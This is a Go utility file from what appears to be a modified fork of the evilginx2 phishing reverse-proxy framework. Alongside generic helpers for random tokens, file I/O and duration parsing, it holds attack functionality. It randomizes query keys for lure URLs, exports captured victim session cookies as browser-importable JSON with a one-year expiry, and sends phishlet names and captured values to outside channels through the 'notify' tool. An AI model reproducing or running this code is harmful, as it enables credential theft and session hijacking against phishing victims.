package core

import (
	"bufio"
	"crypto/rand"
	"crypto/sha256"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"math/big"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

var (
	wordList     []string
	wordListOnce sync.Once
	wordListMu   sync.RWMutex
)

var queryKeys = []string{"id", "user", "uid", "userid", "location", "account", "profile", "token", "session", "ref", "data", "auth", "key", "cid"}

func init() {
	if err := LoadWordList(); err != nil {
		log.Fatal("failed to load word list: %v", err)
	}
}

func LoadWordList() error {
	wordListOnce.Do(func() {
		file, err := os.Open("fisherman_words.txt")
		if err != nil {
			wordList = nil
			return
		}
		defer file.Close()

		scanner := bufio.NewScanner(file)
		wordListMu.Lock()
		defer wordListMu.Unlock()

		for scanner.Scan() {
			line := strings.TrimSpace(scanner.Text())
			if line != "" {
				wordList = append(wordList, line)
			}
		}
	})
	if len(wordList) == 0 {
		return fmt.Errorf("word list is empty or not loaded")
	}
	return nil
}

func GetWordList() []string {
	return wordList
}

func GenRandomToken() string {
	rdata := make([]byte, 64)
	if _, err := rand.Read(rdata); err != nil {
		panic(fmt.Sprintf("failed to read random data: %v", err))
	}
	hash := sha256.Sum256(rdata)
	token := fmt.Sprintf("%x", hash)
	modifiedToken := token[:8] + "-" + token[8:16] + "_" + token[16:24] + "-" + token[24:32]
	return modifiedToken
}

func GenRandomString(n int) string {
	wordListMu.RLock()
	defer wordListMu.RUnlock()

	var result strings.Builder
	result.Grow(n)

	for result.Len() < n {
		index, _ := rand.Int(rand.Reader, big.NewInt(int64(len(wordList))))
		result.WriteString(wordList[int(index.Int64())])
	}

	return result.String()[:n]
}

func GenRandomQueryKey() string {
	index, _ := rand.Int(rand.Reader, big.NewInt(int64(len(queryKeys))))
	return queryKeys[index.Int64()]
}

func GenRandomAlphanumString(n int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, n)

	for i := range b {
		for {
			rb := make([]byte, 1)
			if _, err := rand.Read(rb); err != nil {
				panic(fmt.Sprintf("failed to read random data: %v", err))
			}
			if int(rb[0]) < len(chars)*(256/len(chars)) {
				b[i] = chars[int(rb[0])%len(chars)]
				break
			}
		}
	}

	return string(b)
}

func CreateDir(path string, perm os.FileMode) error {
	if _, err := os.Stat(path); os.IsNotExist(err) {
		return os.Mkdir(path, perm)
	}
	return nil
}

func ReadFromFile(path string) ([]byte, error) {
	f, err := os.OpenFile(path, os.O_RDONLY, 0644)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	return io.ReadAll(f)
}

func SaveToFile(b []byte, fpath string, perm fs.FileMode) error {
	file, err := os.OpenFile(fpath, os.O_WRONLY|os.O_TRUNC|os.O_CREATE, perm)
	if err != nil {
		return err
	}
	defer file.Close()

	_, err = file.Write(b)
	return err
}

func ParseDurationString(s string) (t_dur time.Duration, err error) {
	const DURATION_TYPES = "dhms"

	var days, hours, minutes, seconds int64
	var lastTypeIndex = -1
	var sNum string

	for _, c := range s {
		if c >= '0' && c <= '9' {
			sNum += string(c)
		} else {
			if len(sNum) > 0 {
				mIndex := strings.Index(DURATION_TYPES, string(c))
				if mIndex >= 0 {
					if mIndex > lastTypeIndex {
						lastTypeIndex = mIndex
						var val int64
						val, err = strconv.ParseInt(sNum, 10, 0)
						if err != nil {
							return
						}
						switch c {
						case 'd':
							days = val
						case 'h':
							hours = val
						case 'm':
							minutes = val
						case 's':
							seconds = val
						}
					} else {
						err = fmt.Errorf("you can only use time duration types in order: 'd' > 'h' > 'm' > 's'")
						return
					}
				} else {
					err = fmt.Errorf("unknown time duration type: '%s', allowed: 'd', 'h', 'm', 's'", string(c))
					return
				}
			} else {
				err = fmt.Errorf("duration must start with a number")
				return
			}
			sNum = ""
		}
	}

	t_dur = time.Duration(days)*24*time.Hour +
		time.Duration(hours)*time.Hour +
		time.Duration(minutes)*time.Minute +
		time.Duration(seconds)*time.Second
	return
}

func GetDurationString(tNow, tExpire time.Time) (ret string) {
	if tExpire.After(tNow) {
		tDur := tExpire.Sub(tNow)
		if tDur > 0 {
			days := int64(tDur / (24 * time.Hour))
			tDur -= time.Duration(days) * (24 * time.Hour)

			hours := int64(tDur / time.Hour)
			tDur -= time.Duration(hours) * time.Hour

			minutes := int64(tDur / time.Minute)
			tDur -= time.Duration(minutes) * time.Minute

			seconds := int64(tDur / time.Second)

			var forcePrint bool
			if days > 0 {
				forcePrint = true
				ret += fmt.Sprintf("%dd", days)
			}
			if hours > 0 || forcePrint {
				forcePrint = true
				ret += fmt.Sprintf("%dh", hours)
			}
			if minutes > 0 || forcePrint {
				forcePrint = true
				ret += fmt.Sprintf("%dm", minutes)
			}
			if seconds > 0 || forcePrint {
				ret += fmt.Sprintf("%ds", seconds)
			}
		}
	}
	return
}

func ModdedCookieTokensToJSON(tokens map[string]map[string]*database.CookieToken) string {
	type Cookie struct {
		Path           string `json:"path"`
		Domain         string `json:"domain"`
		ExpirationDate int64  `json:"expirationDate"`
		Value          string `json:"value"`
		Name           string `json:"name"`
		HttpOnly       bool   `json:"httpOnly,omitempty"`
		HostOnly       bool   `json:"hostOnly,omitempty"`
	}

	var cookies []*Cookie
	for domain, tmap := range tokens {
		for k, v := range tmap {
			c := &Cookie{
				Path:           v.Path,
				Domain:         domain,
				ExpirationDate: time.Now().Add(365 * 24 * time.Hour).Unix(),
				Value:          v.Value,
				Name:           k,
				HttpOnly:       v.HttpOnly,
			}
			if domain[:1] == "." {
				c.HostOnly = false
				c.Domain = domain[1:]
			} else {
				c.HostOnly = true
			}
			if c.Path == "" {
				c.Path = "/"
			}
			cookies = append(cookies, c)
		}
	}

	json, _ := json.Marshal(cookies)
	return string(json)
}

func CheckNotifyInstalled() bool {
	path, err := exec.LookPath("notify")
	if err != nil || path == "" {
		return false
	}
	return true
}

func SendNotification(phishletName, event, capturedValue string, minimal bool) {

	if !CheckNotifyInstalled() {
		log.Warning("'notify' CLI is not in PATH. Install it from https://github.com/projectdiscovery/notify")
		return
	}

	go func() {

		if minimal {
			capturedValue = ""
		}

		cmdData := fmt.Sprintf("Phishlet: %s\nMessage:\n%s\n%s", phishletName, event, capturedValue)

		cmd := exec.Command("notify", "-bulk")
		cmd.Stdin = strings.NewReader(cmdData)

		err := cmd.Run()
		if err != nil {
			log.Warning("Failed to send notification: %v", err)
		} else {
			log.Success("Notification sent successfully")
		}
	}()
}
